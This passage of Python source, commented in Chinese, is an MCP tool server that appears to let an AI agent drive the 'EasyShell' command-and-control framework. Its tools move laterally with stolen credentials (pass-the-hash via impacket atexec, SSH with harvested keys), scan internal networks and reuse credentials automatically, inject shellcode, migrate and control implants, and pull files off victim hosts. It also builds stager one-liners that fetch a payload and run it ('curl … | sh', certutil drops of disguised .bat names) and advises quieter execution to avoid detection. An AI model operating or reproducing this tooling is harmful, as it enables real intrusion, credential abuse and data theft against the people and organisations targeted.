    out = re.sub(r"\x1b\[[0-9;]*m", "", out).strip()
    if len(out) > 6000:
        out = out[-6000:]
    return (
        f"横向实际执行结果（impacket atexec / SMB Task Scheduler）\n"
        f"凭据 id={credential_id} 用户={user} 目标={target} 认证={'NTLM hash (pass-the-hash)' if is_hash else 'password'}\n"
        f"returncode={proc.returncode}\n{out}"
    )


@mcp.tool()
async def easyshell_lateral_ssh(
    credential_id: int,
    target: str,
    command: str,
    port: int = 22,
    timeout: int = 20,
) -> str:
    """用 TeamServer 已提取的 password 或 ssh_key 私钥凭据通过 SSH 对 Linux/macOS 目标执行真实命令（paramiko）。

    NTLM hash 不能直接用于 SSH；ssh_public_key 公钥也不能登录，请选择 password 或 ssh_key 私钥凭据。
    """
    target = str(target or "").strip()
    command = str(command or "").strip()
    if not target or not command:
        return "参数错误：target 与 command 不能为空"
    api = _get_api()
    resp = await api.get("credentials/list")
    if not _ok(resp):
        return f"读取凭据失败: {_err(resp)}"
    items = resp.get("data") or []
    cred = next((c for c in items if str(c.get("id")) == str(credential_id)), None)
    if not cred:
        return f"凭据 id={credential_id} 不存在"
    secret = str(cred.get("secret") or "")
    user = str(cred.get("username") or "").strip()
    cred_type = str(cred.get("cred_type") or "").lower()
    if not user or not secret:
        return f"凭据 id={credential_id} 缺少 username 或认证材料"
    if cred_type in ("hash", "ssh_public_key") or re.fullmatch(r"[0-9a-fA-F]{32}", secret):
        return "该凭据类型不能直接用于 SSH 登录；请选择 password 或 ssh_key 私钥凭据"
    try:
        import paramiko  # type: ignore
    except Exception as exc:
        return f"缺少 paramiko：{exc}"
    try:
        import io
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        pkey = None
        if cred_type == "ssh_key" or "PRIVATE KEY-----" in secret:
            last_exc = None
            for key_name in ("Ed25519Key", "RSAKey", "ECDSAKey", "DSSKey"):
                key_cls = getattr(paramiko, key_name, None)
                if key_cls is None:
                    continue
                try:
                    pkey = key_cls.from_private_key(io.StringIO(secret))
                    break
                except Exception as exc:
                    last_exc = exc
            if pkey is None:
                return f"SSH 私钥解析失败: {last_exc}"
            client.connect(
                hostname=target, port=int(port), username=user, pkey=pkey,
                timeout=timeout, banner_timeout=timeout, auth_timeout=timeout,
                allow_agent=False, look_for_keys=False,
            )
        else:
            client.connect(
                hostname=target, port=int(port), username=user, password=secret,
                timeout=timeout, banner_timeout=timeout, auth_timeout=timeout,
                allow_agent=False, look_for_keys=False,
            )
        try:
            _stdin, stdout, stderr = client.exec_command(command, timeout=timeout)
            out = stdout.read().decode("utf-8", "replace") + stderr.read().decode("utf-8", "replace")
        finally:
            client.close()
    except Exception as exc:
        return f"SSH 横向执行失败: {exc}"
    # 长口令仍做脱敏；极短口令常与用户名/系统单词重合（如 lab 的 kali/admin），
    # 全局替换会把正常命令输出破坏成不可读的 <redacted>，因此仅对足够长的口令脱敏。
    if len(secret) >= 8:
        out = out.replace(secret, "<redacted>")
    out = out.strip()
    return f"横向实际执行结果（SSH）\n凭据 id={credential_id} 用户={user} 目标={target}:{port}\n{out[-6000:]}"


@mcp.tool()
async def easyshell_lateral_discover(
    cidr: str,
    ports: str = "22,445,135,3389,5985",
    auto_reuse: bool = False,
) -> str:
    """内网主机发现并可按台账凭据尝试真实复用执行（与前端「内网发现与凭据复用」使用同一后端 API）。

    先 TCP 扫描指定 CIDR 的端口，返回开放主机和凭据索引；auto_reuse=True 时对每台主机
    自动选择兼容的已存凭据（SSH 端口用 password/ssh_key，SMB 445 用 NTLM hash）调用
    /lateral/reuse 真实认证并执行演示命令，返回复用结果。
    """
    api = _get_api()
    try:
        port_list = [int(x) for x in re.split(r"[,\s]+", str(ports or "")) if x.strip()]
    except Exception:
        return "ports 格式错误，例如 22,445,135,3389,5985"
    try:
        resp = await api.post("lateral/discover", json_body={"cidr": cidr.strip(), "ports": port_list, "timeout": 450}, timeout=45.0)
    except Exception as exc:
        return f"内网发现失败: {exc}"
    if not _ok(resp):
        return f"内网发现失败: {_err(resp)}"
    data = resp.get("data") or {}
    hosts = data.get("hosts") or []
    creds = data.get("credentials") or []
    lines = [f"网段 {data.get('cidr', cidr)}：发现 {len(hosts)} 台开放端口主机，凭据 {len(creds)} 条"]
    for h in hosts:
        lines.append(f"  {h.get('ip')}  端口={','.join(str(p) for p in (h.get('ports') or []))}")
    if not auto_reuse:
        lines.append("凭据索引：" + ", ".join(f"#{c.get('id')} {c.get('username')}({c.get('cred_type')})" for c in creds[:12]))
        lines.append("如需直接尝试复用，可传 auto_reuse=True 或调用 easyshell_lateral_ssh / easyshell_lateral_atexec。")
        return "\n".join(lines)
    for h in hosts:
        hip = str(h.get("ip") or "")
        hports = set(int(p) for p in (h.get("ports") or []))
        tried = []
        success_line = None
        if 22 in hports:
            for c in creds:
                if str(c.get("cred_type") or "").lower() in ("password", "ssh_key"):
                    tried.append((c, "ssh"))
        if 445 in hports:
            for c in creds:
                if str(c.get("cred_type") or "").lower() == "hash":
                    tried.append((c, "atexec"))
        if not tried:
            lines.append(f"  {hip}: 未找到匹配凭据")
            continue
        for chosen, method in tried:
            body = {
                "credential_id": chosen.get("id"), "target": hip, "method": method,
                "port": 22 if method == "ssh" else None,
                "command": "id; uname -a; echo credential_reuse_ok" if method == "ssh" else "cmd /c whoami",
                "timeout": 30,
            }
            try:
                rr = await api.post("lateral/reuse", json_body=body, timeout=45.0)
                d = rr.get("data") or {}
                tail = str(d.get("output") or d.get("error") or rr.get("error") or rr.get("data") or "")[-400:]
                if d.get("ok"):
                    success_line = f"  {hip}: 凭据#{chosen.get('id')}({chosen.get('username')}) {method} -> 成功  {tail.replace(chr(10), ' | ')}"
                    break
            except Exception as exc:
                tail = f"异常 {exc}"
        if success_line:
            lines.append(success_line)
        else:
            lines.append(f"  {hip}: 尝试 {len(tried)} 条匹配凭据均未成功")
    return "\n".join(lines)


# ============================================================
# 本机 HTTP（Nacos/禅道等，不经植入体）
# ============================================================

@mcp.tool()
async def easyshell_send_http(
    url: str,
    method: str = "GET",
    headers: str = "",
    body: str = "",
    timeout: int = 30,
) -> str:
    """从 MCP 运行环境直接发 HTTP 请求（探测 Nacos/禅道等，不经隧道）。

    Args:
        url: 目标 URL
        method: GET/POST/PUT/DELETE
        headers: 每行 Key: Value
        body: 请求体
        timeout: 超时秒数
    """
    hdrs = _parse_headers(headers)
    try:
        async with httpx.AsyncClient(timeout=timeout, follow_redirects=True) as client:
            r = await client.request(method.upper(), url, headers=hdrs, content=body or None)
        parts = [f"HTTP {r.status_code}", f"URL: {url}"]
        for k, v in list(r.headers.items())[:12]:
            parts.append(f"{k}: {v}")
        parts.append("")
        text = r.text
        parts.append(_truncate(text, 6000))
        return "\n".join(parts)
    except Exception as e:
        return f"请求失败: {e}"


# ============================================================
# 植入体详情 / 备注 / 进程操作
# ============================================================

@mcp.tool()
async def easyshell_get_client(uid: str) -> str:
    """获取单个植入体详细信息。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    items = await _fetch_clients(api)
    if not items:
        return "查询失败或无客户端"
    uid_in = uid.strip()
    try:
        uid_resolved = await _op_uid(api, uid_in)
    except ValueError as e:
        return str(e)
    for c in items:
        if str(c.get("Uid", "")).strip() == uid_resolved:
            lines = [f"UID: {c.get('Uid')}"]
            for k in ("Computer", "InternalIP", "ExternalIP", "Username", "Listener",
                       "Online", "Sleep", "Arch", "Group", "Note", "Pid", "Process", "ParentUid"):
                if c.get(k) not in (None, ""):
                    lines.append(f"  {k}: {c.get(k)}")
            return "\n".join(lines)
    return f"未找到 UID: {uid_in}"


@mcp.tool()
async def easyshell_get_note(uid: str) -> str:
    """读取植入体备注。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    resp = await api.get("client/note/get", params={"uid": uid.strip()})
    if _ok(resp):
        note = resp.get("data") or ""
        return note if note else "(无备注)"
    return f"读取失败: {_err(resp)}"


@mcp.tool()
async def easyshell_save_note(uid: str, content: str) -> str:
    """保存植入体备注（渗透笔记）。

    Args:
        uid: 植入体 UID
        content: 备注内容
    """
    api = _get_api()
    resp = await api.post("client/note/save", json_body={"uid": uid.strip(), "noteContent": content})
    if _ok(resp):
        return f"已保存备注 uid={uid}"
    return f"保存失败: {_err(resp)}"


@mcp.tool()
async def easyshell_kill_process(uid: str, pid: str) -> str:
    """结束植入体上的进程。

    Args:
        uid: 植入体 UID
        pid: 目标 PID
    """
    api = _get_api()
    resp = await api.post("client/pid/kill", json_body={"uid": uid.strip(), "pid": str(pid)})
    if _ok(resp):
        return f"已下发 kill {pid}"
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_inject_process(
    uid: str,
    pid: str,
    arch: str = "x64",
    listener: str = "",
    allocator: str = "virtualalloc",
    execute: str = "rtlcreateuserthread",
) -> str:
    """向目标进程注入 shellcode（Windows）。

    Args:
        uid: 植入体 UID
        pid: 目标 PID
        arch: x64 | x86
        listener: 监听器连接串，如 websocket://1.2.3.4:8080
        allocator: virtualalloc（当前 PEMAP 大载荷已验证）| ntmapview
        execute: rtlcreateuserthread（默认）| auto | createremotethread | apc
    """
    api = _get_api()
    resp = await api.post("client/pid/inject", json_body={
        "uid": uid.strip(), "pid": str(pid), "arch": arch,
        "listener": listener, "allocator": allocator, "execute": execute,
    })
    if _ok(resp):
        return f"已下发注入 PID={pid}（allocator={allocator}, execute={execute}）；用 easyshell_list_clients 复核新会话"
    return f"失败: {resp.get('error') or _err(resp)}"


@mcp.tool()
async def easyshell_migrate_process(
    uid: str,
    pid: str,
    arch: str = "x64",
    listener: str = "",
    allocator: str = "virtualalloc",
    execute: str = "rtlcreateuserthread",
) -> str:
    """迁移植入体到目标进程（Windows）。

    Args:
        uid: 植入体 UID
        pid: 目标 PID
        arch: x64 | x86
        listener: 监听器连接串
        allocator: virtualalloc（默认）| ntmapview
        execute: rtlcreateuserthread（默认）| auto | createremotethread | apc
    """
    api = _get_api()
    resp = await api.post("client/pid/migrate", json_body={
        "uid": uid.strip(), "pid": str(pid), "arch": arch,
        "listener": listener, "allocator": allocator, "execute": execute,
    })
    if _ok(resp):
        return f"已下发迁移 PID={pid}"
    return f"失败: {resp.get('error') or _err(resp)}"


# ============================================================
# 文件下载（植入体 → TeamServer → 本机）
# ============================================================

@mcp.tool()
async def easyshell_request_download(uid: str, remote_path: str, is_dir: bool = False) -> str:
    """请求从植入体下载文件到 TeamServer（异步，需轮询进度）。

    Args:
        uid: 植入体 UID
        remote_path: 植入体上的完整文件路径
        is_dir: 为 True 时将该目录打包成 ZIP 后下载（任务行 filePath 仍是目录路径）
    """
    api = _get_api()
    resp = await api.post("client/file/download", json_body={
        "uid": uid.strip(), "filePath": remote_path, "isDir": bool(is_dir),
    })
    if _ok(resp):
        kind = "文件夹打包" if is_dir else "文件"
        return f"已下发{kind}下载: {remote_path}。用 easyshell_list_downloads 查看进度"
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_list_downloads(uid: str = "") -> str:
    """列出文件下载任务进度。

    Args:
        uid: 可选，按植入体过滤
    """
    api = _get_api()
    params = {"uid": uid.strip()} if uid.strip() else None
    resp = await api.get("client/downloads/info", params=params)
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无下载任务"
    lines = ["UID | 路径 | 状态 | 进度", "-" * 80]
    for d in items[:30]:
        # /client/downloads/info 现在返回 camelCase（uid/filePath/fileSizeBytes/
        # downloadedSizeBytes/downloadState）。旧版这里读 PascalCase，现场所有行都变成
        # `? | ? | ?`；保留 PascalCase 仅作旧服务端兼容。
        size = int(d.get("fileSizeBytes") or d.get("FileSize") or 0)
        done = int(d.get("downloadedSizeBytes") or d.get("DownloadedSize") or 0)
        state = str(d.get("downloadState") or d.get("DownloadState") or d.get("queueState") or "?")
        if size > 0:
            part = min(100, done * 100 // size)
            pct = f"{done}/{size} ({part}%)"
        else:
            pct = f"{done}/{size}" if done or size else state
        lines.append(
            "  %-8s | %s | %-10s | %s"
            % (
                str(d.get("uid") or d.get("Uid") or "?")[:8],
                str(d.get("filePath") or d.get("FilePath") or "?"),
                state[:10],
                pct,
            )
        )
    return "\n".join(lines)


@mcp.tool()
async def easyshell_pull_download(uid: str, remote_path: str, local_path: str) -> str:
    """将 TeamServer 已下载完成的文件保存到本机。

    Args:
        uid: 植入体 UID
        remote_path: 原植入体文件路径
        local_path: 本机保存路径
    """
    api = _get_api()
    try:
        data = await api.download_binary(
            "client/downloads/downloaded_file",
            json_body={"uid": uid.strip(), "filePath": remote_path},
            timeout=600,
        )
    except Exception as e:
        return f"拉取失败: {e}（确认 easyshell_list_downloads 显示已完成）"
    if not data:
        return "空文件或下载未完成"
    p = Path(local_path)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(data)
    return f"已保存 {len(data)} bytes → {local_path}"


@mcp.tool()
async def easyshell_upload_status(uid: str) -> str:
    """查看植入体文件上传进度。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    try:
        uid = await _op_uid(api, uid.strip())
    except ValueError as e:
        return str(e)
    resp = await api.get("client/uploads/info", params={"uid": uid})
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无上传任务"
    lines = ["文件名 | 进度 | 大小 | 状态", "-" * 60]
    for u in items[:20]:
        lines.append(_format_upload_job(u))
    return "\n".join(lines)


# ============================================================
# 插件执行 / 正向连接
# ============================================================

@mcp.tool()
async def easyshell_execute_plugin(uid: str, plugin_id: int, args: str = "") -> str:
    """执行已登记插件（plugin 表中的 id）。

    **有插件就用插件**：这是比"上传工具再 exec_cmd"更安静的执行方式（少落地文件、少起进程）。
    开始执行类任务前先用 easyshell_list_plugins 看有没有能直接用的登记插件。

    Args:
        uid: 植入体 UID
        plugin_id: easyshell_list_plugins 中 registered 来源的 id
        args: 参数字符串
    """
    api = _get_api()
    resp = await api.post("plugin/execute", json_body={
        "id": plugin_id, "uid": uid.strip(), "args": args,
    })
    if _ok(resp):
        return f"已执行插件 id={plugin_id} args={args}"
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_forward_connect(
    conn_type: str,
    address: str,
    proxy: str = "",
) -> str:
    """正向连接植入体（TeamServer 主动连出）。

    Args:
        conn_type: websocket | tcp
        address: 目标 host:port
        proxy: 可选 SOCKS5 代理，如 socks5://127.0.0.1:1080
    """
    api = _get_api()
    resp = await api.post("forward-connection", json_body={
        "type": conn_type.strip().lower(),
        "address": address.strip(),
        "proxy": proxy.strip(),
    })
    if _ok(resp):
        data = resp.get("data") or {}
        return (
            f"正向连接已建立\n"
            f"  temp_uid: {data.get('temp_uid')}\n"
            f"  server: {data.get('server') or data.get('type')}\n"
            f"  {data.get('message', '')}"
        )
    return f"失败: {_err(resp)}"


# ============================================================
# 监听器管理
# ============================================================

@mcp.tool()
async def easyshell_listener_control(action: str, listen_address: str) -> str:
    """开启/关闭/删除监听器。

    Args:
        action: open | close | delete
        listen_address: 监听地址，如 0.0.0.0:8080
    """
    api = _get_api()
    action = action.strip().lower()
    path_map = {"open": "listener/open", "close": "listener/close", "delete": "listener/delete"}
    if action not in path_map:
        return "action 必须是 open / close / delete"
    resp = await api.post(path_map[action], json_body={"listenAddress": listen_address.strip()})
    if _ok(resp):
        return f"监听器 {listen_address} 已 {action}"
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_add_listener(
    listener_type: str,
    listen_address: str,
    connect_address: str,
    ws_path: str = "/ws",
) -> str:
    """添加并启动监听器（常用 websocket/tcp）。

    Args:
        listener_type: websocket | tcp | kcp | http-beacon | https-beacon | dns | oss
        listen_address: 监听地址 host:port
        connect_address: 植入体回连地址 host:port
        ws_path: WebSocket 路径（websocket 类型）
    """
    api = _get_api()
    body = {
        "type": _normalize_listener_type(listener_type),
        "listenAddress": listen_address.strip(),
        "connectAddress": connect_address.strip(),
        "wsPath": ws_path,
        "defaultSleepSec": 5,
        "jitterPercent": 8,
    }
    resp = await api.post("listener/add", json_body=body)
    if _ok(resp):
        msg = f"已添加监听器 {listener_type} {listen_address}"
        connect = connect_address.strip()
        cparts = _parse_oneclick_connect(connect, listener_type)
        chost = str(cparts.get("host") or "")
        if _is_private_ipv4(chost):
            msg += (
                f"\n注：connect={connect} 指向内网地址。"
                "若这是跳板机/级联桥地址，一键上线命令拉不到（分阶段端点在监听器自己的端口上）；"
                "内网横向请直接用 easyshell_cascade_deliver。"
            )
        return msg
    return f"失败: {_err(resp)}"


# ============================================================
# 监听器一键上线（分阶段脚本 / 临时窗口）
#
# 为什么要有这一组工具：
#   控制台里「一键上线」命令是**前端现拼**的（easyshell_web/src/views/listener/listener.vue
#   的 onlineWindowsOneLiner / onlineLinuxOneLiner / onlineMacOneLiner），服务端只负责：
#     1) 系统设置 one_click_stage_path（默认 /file）决定脚本路径；
#     2) GET <scheme>://<connectAddress><basePath><path>[/win] 直接吐脚本 / PE；
#     3) 这个 GET 只有在「永久开关 one_click_stage_enabled」或「该监听器的临时窗口」内
#        才放行，否则 http.NotFound —— 目标上 curl/certutil 拿到的就是 404。
#   临时窗口默认 900 秒（15 分钟，服务端 defaultStageTempUnlockSec），上限 3600 秒；
#   窗口只存在内存里，TeamServer 重启即失效。所以命令**每次都要重新获取**：
#   先重新开窗，再拿一条新命令（Windows 落地文件名也会换）。
# ============================================================

_ONE_CLICK_TYPES = {"websocket", "tcp", "http-beacon", "https-beacon", "doh"}
_ONE_CLICK_DEFAULT_PATH = "/file"   # 服务端 defaultOneClickStagePath
_ONE_CLICK_TEMP_SEC = 900           # 服务端 defaultStageTempUnlockSec / defaultWebDeliveryTempUnlockSec
_ONE_CLICK_MAX_SEC = 3600           # 服务端 maxTempUnlockSec
# 与 easyshell_web/src/views/listener/procnamesConfig.ts（服务端 metainfo 同名表）保持一致
_ONE_CLICK_BAT_NAMES = (
    "PrefSyncTask.bat",
    "SvcHealthCheck.bat",
    "LocaleUpdate.bat",
    "RelayBootstrap.bat",
    "DeskPrefsRun.bat",
)


def _clamp_unlock_seconds(seconds: int) -> int:
    try:
        sec = int(seconds)
    except (TypeError, ValueError):
        return _ONE_CLICK_TEMP_SEC
    if sec <= 0:
        return _ONE_CLICK_TEMP_SEC
    return min(sec, _ONE_CLICK_MAX_SEC)


def _oneclick_type_supported(listener_type: str) -> bool:
    """KCP/UDP、DNS、OSS 没有 curl/certutil 能拉的 HTTP 端点，不支持一键命令。"""
    return str(listener_type or "").strip().lower() in _ONE_CLICK_TYPES


def _parse_oneclick_connect(connect: str, listener_type: str = "") -> dict:
    """把监听器的 ConnectAddress 拆成 scheme/host/port/basePath。

    规则与前端 parseConnectForOnline 一致：支持 `https://`、`host:port`、
    `host:port/prefix`、`[ipv6]:port`，以及 `a|b` 这种多地址取第一个。
    """
    c = str(connect or "").strip()
    if "|" in c:
        c = c.split("|", 1)[0].strip()
    scheme = "http"
    low = c.lower()
    if low.startswith("https://"):
        scheme, c = "https", c[8:].strip()
    elif low.startswith("http://"):
        c = c[7:].strip()
    elif str(listener_type or "").strip().lower() in ("https-beacon", "doh"):
        scheme = "https"
    base_path = ""
    slash = c.find("/")
    if slash >= 0:
        base_path = c[slash:]
        if len(base_path) > 1 and base_path.endswith("/"):
            base_path = base_path[:-1]
        if base_path == "/":
            base_path = ""
        c = c[:slash]
    host = c
    port = "443" if scheme == "https" else "80"
    if c.startswith("["):
        end = c.find("]")
        if end > 0:
            host = c[: end + 1]
            rest = c[end + 1:]
            if rest.startswith(":"):
                port = rest[1:] or port
    else:
        i = c.rfind(":")
        if i > 0:
            host, port = c[:i], (c[i + 1:] or port)
    return {"scheme": scheme, "host": host, "port": port, "basePath": base_path}


def _fmt_host_port(host: str, port: str) -> str:
    if ":" in host and not host.startswith("["):
        return f"[{host}]:{port}"
    return f"{host}:{port}"


def _oneclick_needs_small_payload(connect: str) -> bool:
    """云函数出口（腾讯 SCF / API 网关）单包小，脚本必须落 UPX 版（-u）。"""
    c = str(connect or "").strip().lower()
    if "|" in c:
        c = c.split("|", 1)[0].strip()
    return any(k in c for k in ("tencentscf.com", "apigw.tencentcs.com", "scf.tencentcloudapi.com"))


def _oneclick_stage_path(cfg_path: str, connect: str, os_name: str, legacy_upx: bool) -> str:
    base = str(cfg_path or "").strip() or _ONE_CLICK_DEFAULT_PATH
    if not base.startswith("/"):
        base = "/" + base
    if len(base) > 1 and base.endswith("/"):
        base = base[:-1]
    force_upx = bool(legacy_upx) or _oneclick_needs_small_payload(connect)
    if os_name == "windows":
        base = f"{base}/win"
    return f"{base}-u" if force_upx else base


def build_oneclick_command(
    os_name: str = "windows",
    connect: str = "",
    listener_type: str = "",
    stage_path: str = _ONE_CLICK_DEFAULT_PATH,
    legacy_upx: bool = False,
    filename: str = "",
) -> dict:
    """纯函数：按控制台同一套规则拼一键上线命令（不联网，便于离线回归）。

    返回 {"ok": True, "os", "url", "stage_path", "command", "filename"}
    或 {"ok": False, "error": "..."}。
    """
    osn = str(os_name or "windows").strip().lower()
    if osn in ("win", "win32", "windows"):
        osn = "windows"
    elif osn in ("linux", "unix"):
        osn = "linux"
    elif osn in ("darwin", "mac", "macos", "osx"):
        osn = "darwin"
    else:
        return {"ok": False, "error": f"os_name 必须是 windows / linux / darwin（收到 {os_name}）"}

    parsed = _parse_oneclick_connect(connect, listener_type)
    if not parsed["host"]:
        return {"ok": False, "error": "监听器没有可用的连接地址（ConnectAddress 为空）"}
    base_url = (
        f"{parsed['scheme']}://{_fmt_host_port(parsed['host'], parsed['port'])}{parsed['basePath']}"
    )
    path = _oneclick_stage_path(stage_path, connect, osn, legacy_upx)
    url = base_url + path
    insecure = " -k" if parsed["scheme"] == "https" else ""
    wget_insecure = " --no-check-certificate" if parsed["scheme"] == "https" else ""

    name = ""
    if osn == "windows":
        name = str(filename or "").strip() or random.choice(_ONE_CLICK_BAT_NAMES)
        if not name.lower().endswith((".bat", ".cmd", ".exe")):
            name += ".bat"
        tmp = f"%TEMP%\\{name}"
        command = (
            f'(curl.exe -fsSL{insecure} -o "{tmp}" "{url}" && call "{tmp}") '
            f'|| (certutil.exe -urlcache -split -f {url} "{tmp}" && call "{tmp}")'
        )
    elif osn == "linux":
        command = f"(curl -fsSL{insecure} -m180 '{url}'||wget -T180 -q{wget_insecure} '{url}')|sh"
    else:  # darwin
        command = f'/bin/bash -c "$(curl -fsSL{insecure} -m180 \'{url}\')"'

    return {"ok": True, "os": osn, "url": url, "stage_path": path, "command": command, "filename": name}


async def _settings_map(api) -> dict:
    """系统设置读成 {Name: Value}；读失败就当全空（按默认值继续，不让工具整体失败）。"""
    try:
        resp = await api.get("settings/list")
    except Exception:
        return {}
    if not _ok(resp):
        return {}
    rows = resp.get("data") or []
    out: dict[str, str] = {}
    if isinstance(rows, list):
        for r in rows:
            if isinstance(r, dict) and r.get("Name"):
                out[str(r["Name"])] = str(r.get("Value", ""))
    return out


def _bool_setting(settings: dict, name: str) -> bool:
    return str(settings.get(name, "")).strip().lower() in ("true", "1", "yes")


def _fmt_until(until_unix: int) -> str:
    try:
        return time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(int(until_unix)))
    except Exception:
        return str(until_unix)


async def _pick_listener(api, listen_address: str) -> tuple[Optional[dict], str]:
    """按监听地址挑监听器；留空则挑第一个「运行中 + 类型支持一键」的。"""
    resp = await api.get("listener/list", params={"page": 1, "page_size": 500})
    if not _ok(resp):
        return None, f"查询监听器失败: {_err(resp)}"
    data = resp.get("data") or {}
    items = data if isinstance(data, list) else (data.get("list") or [])
    rows = [it for it in items if isinstance(it, dict)]
    if not rows:
        return None, "无监听器，先 easyshell_add_listener 建一个"
    want = str(listen_address or "").strip()
    if want:
        for it in rows:
            if str(it.get("ListenAddress", "")).strip() == want:
                return it, ""
        addrs = ", ".join(str(it.get("ListenAddress", "?")) for it in rows[:8])
        return None, f"没找到监听地址 {want}；现有：{addrs}"
    for it in rows:
        if it.get("Status") == 1 and _oneclick_type_supported(it.get("Type", "")):
            return it, ""
    for it in rows:
        if _oneclick_type_supported(it.get("Type", "")):
            return it, ""
    return None, "现有监听器类型都不支持一键上线（需 websocket/tcp/http-beacon/https-beacon/doh）"


@mcp.tool()
async def easyshell_listener_stage_unlock(listen_address: str, duration_seconds: int = 900) -> str:
    """临时开放监听器上的一键脚本路径与分阶段下载（默认 900 秒 = 15 分钟，上限 3600）。

    只开窗口、不返回命令。窗口过期后目标拉脚本会 404，需要重新调用一次。
    系统设置开了「监听器一键上线（永久）」时不需要调用本工具。

    Args:
        listen_address: 监听地址（必须与监听器表里的 ListenAddress 完全一致）
        duration_seconds: 窗口时长，默认 900（15 分钟），服务端上限 3600
    """
    api = _get_api()
    addr = str(listen_address or "").strip()
    if not addr:
        return "listen_address 必填（如 0.0.0.0:8080）"
    sec = _clamp_unlock_seconds(duration_seconds)
    settings = await _settings_map(api)
    permanent = _bool_setting(settings, "one_click_stage_enabled")
    resp = await api.post(
        "listener/stage-temp-unlock", json_body={"listenAddress": addr, "durationSeconds": sec}
    )
    if not _ok(resp):
        return f"开窗失败: {_err(resp)}"
    d = resp.get("data") or {}
    lines = [
        f"已临时开放 {addr} 的一键脚本路径与分阶段下载",
        f"  有效期: {d.get('seconds', sec)} 秒（至 {_fmt_until(d.get('until') or 0)}）",
    ]
    if permanent:
        lines.append("  注：系统设置已永久开启 one_click_stage_enabled，本窗口非必需")
    lines.append("  窗口在内存里，TeamServer 重启即失效；过期后重新开窗并重新取命令")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_oneclick_command(
    listen_address: str = "",
    os_name: str = "windows",
    stage_path: str = "",
    legacy_upx: bool = False,
    filename: str = "",
    duration_seconds: int = 900,
    unlock: bool = True,
) -> str:
    """生成监听器的「一键上线」命令（可直接在目标 shell / webshell 里执行）。

    与控制台「一键上线」等价：按监听器 ConnectAddress 拼出脚本 URL，
    Windows 落 `%TEMP%\\<随机名>.bat`（curl.exe，回退 certutil），Linux `|sh`，macOS `bash -c`。
    默认先开一个 15 分钟窗口（系统设置已永久开启时跳过）；窗口过期后必须**重新获取命令**。

    Args:
        listen_address: 监听地址；留空则自动挑第一个运行中且支持一键的监听器
        os_name: windows | linux | darwin
        stage_path: 覆盖系统设置 one_click_stage_path（单段路径，如 /file、/update）
        legacy_upx: 强制用 UPX 小体积脚本（-u）；腾讯 SCF / API 网关出口会自动启用
        filename: Windows 落地文件名（默认随机取内置名单里的名字）
        duration_seconds: 临时窗口时长，默认 900（15 分钟），上限 3600
        unlock: 是否顺便开窗（已永久开启时可设 False）
    """
    api = _get_api()
    lis, why = await _pick_listener(api, listen_address)
    if not lis:
        return why
    ltype = str(lis.get("Type", "")).strip()
    addr = str(lis.get("ListenAddress", "")).strip()
    connect = str(lis.get("ConnectAddress", "")).strip()
    if not _oneclick_type_supported(ltype):
        return (
            f"监听器 {addr}（{ltype}）不支持一键上线：KCP/UDP、DNS、OSS 没有 curl/certutil 能拉的 HTTP 端点。\n"
            "改用 websocket / tcp / http-beacon / https-beacon / doh，或用 easyshell_gen_payload 生成客户端。"
        )
    if lis.get("Status") != 1:
        return f"监听器 {addr}（{ltype}）是停止状态，先 easyshell_listener_control('open', '{addr}')"

    settings = await _settings_map(api)
    permanent = _bool_setting(settings, "one_click_stage_enabled")
    cfg_path = str(stage_path or "").strip() or str(settings.get("one_click_stage_path") or "").strip()
    built = build_oneclick_command(
        os_name=os_name,
        connect=connect,
        listener_type=ltype,
        stage_path=cfg_path or _ONE_CLICK_DEFAULT_PATH,
        legacy_upx=legacy_upx,
        filename=filename,
    )
    if not built.get("ok"):
        return f"生成失败: {built.get('error')}"

    out = [
        f"监听器: {ltype}://{connect}（listen {addr}）",
        f"脚本 URL: {built['url']}",
    ]
    if permanent:
        out.append("窗口: 系统设置已永久开启 one_click_stage_enabled（无 15 分钟限制）")
    elif unlock:
        sec = _clamp_unlock_seconds(duration_seconds)
        resp = await api.post(
            "listener/stage-temp-unlock", json_body={"listenAddress": addr, "durationSeconds": sec}
        )
        if not _ok(resp):
            out.append(f"窗口: 开窗失败 → {_err(resp)}（目标拉脚本会 404）")
        else:
            d = resp.get("data") or {}
            out.append(
                f"窗口: 已临时开放 {d.get('seconds', sec)} 秒（至 {_fmt_until(d.get('until') or 0)}），"
                "过期后命令行会 404，需重新获取"
            )
    else:
        out.append("窗口: 未开窗（unlock=False）；系统永久开关未开时目标会拿到 404")
    out.append("")
    out.append(f"[{built['os']}] 一键上线命令：")
    out.append(built["command"])
    out.append("")
    out.append(
        "提醒：窗口 15 分钟、只存在内存里；每次上线前重新 easyshell_oneclick_command 取新命令"
        "（Windows 落地名也会换），不要复用旧的。"
    )
    # 级联护栏：一键命令里的 URL 用的是 connect 地址。connect 指向内网 IP 时，
    # 只有「能访问那个内网地址」的主机才拉得到 —— 内网子机通常访问不到，属于白跑。
    try:
        parts = _parse_oneclick_connect(connect, ltype)
        chost = str(parts.get("host") or "")
        if _is_private_ipv4(chost):
            out += [
                "",
                f"⚠ 级联护栏：该监听器 connect={connect} 指向内网地址。",
                "  这条命令只适合「能访问该地址的主机」；若目标是内网深处、只能到跳板机，",
                "  请改用 easyshell_cascade_deliver（它把 URL 指向跳板机并带 ?proxy= 桥地址），",
                "  否则子机会一直拉不动载荷、也连不上 C2。",
            ]
    except Exception:
        pass
    return "\n".join(out)


# ============================================================
# Web 投递 / TCP 端口转发隧道
# ============================================================

@mcp.tool()
async def easyshell_list_webdelivery() -> str:
    """列出 Web 投递任务。"""
    api = _get_api()
    resp = await api.get("webdelivery/list")
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无 Web 投递"
    lines = ["端口 | OS/Arch | 监听器 | 状态 | 下载URL", "-" * 90]
    for w in items[:20]:
